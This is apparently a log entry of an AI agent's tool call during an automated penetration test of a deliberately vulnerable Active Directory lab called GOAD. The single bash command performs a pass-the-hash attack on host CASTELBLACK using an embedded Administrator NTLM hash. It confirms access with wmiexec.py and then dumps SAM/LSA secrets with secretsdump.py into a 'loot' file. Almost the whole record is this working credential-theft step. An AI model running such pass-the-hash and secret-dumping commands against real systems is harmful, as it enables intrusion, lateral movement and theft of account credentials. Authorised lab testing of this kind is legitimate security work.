# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对 CASTELBLACK 以管理员哈希转储 SAM/LSA 并确认身份","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 H=aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4; echo '=== whoami on CASTELBLACK ==='; timeout 60 python3 ~/.local/bin/wmiexec.py -hashes $H Administrator@192.168.56.22 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -3; echo '=== secretsdump CASTELBLACK ==='; timeout 200 python3 ~/.local/bin/secretsdump.py -hashes $H Administrator@192.168.56.22 -outputfile /tmp/goad/loot/srv02_dump.txt 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | head -35","timeout":300},"identifier":"srv02_secretsdump"}
```

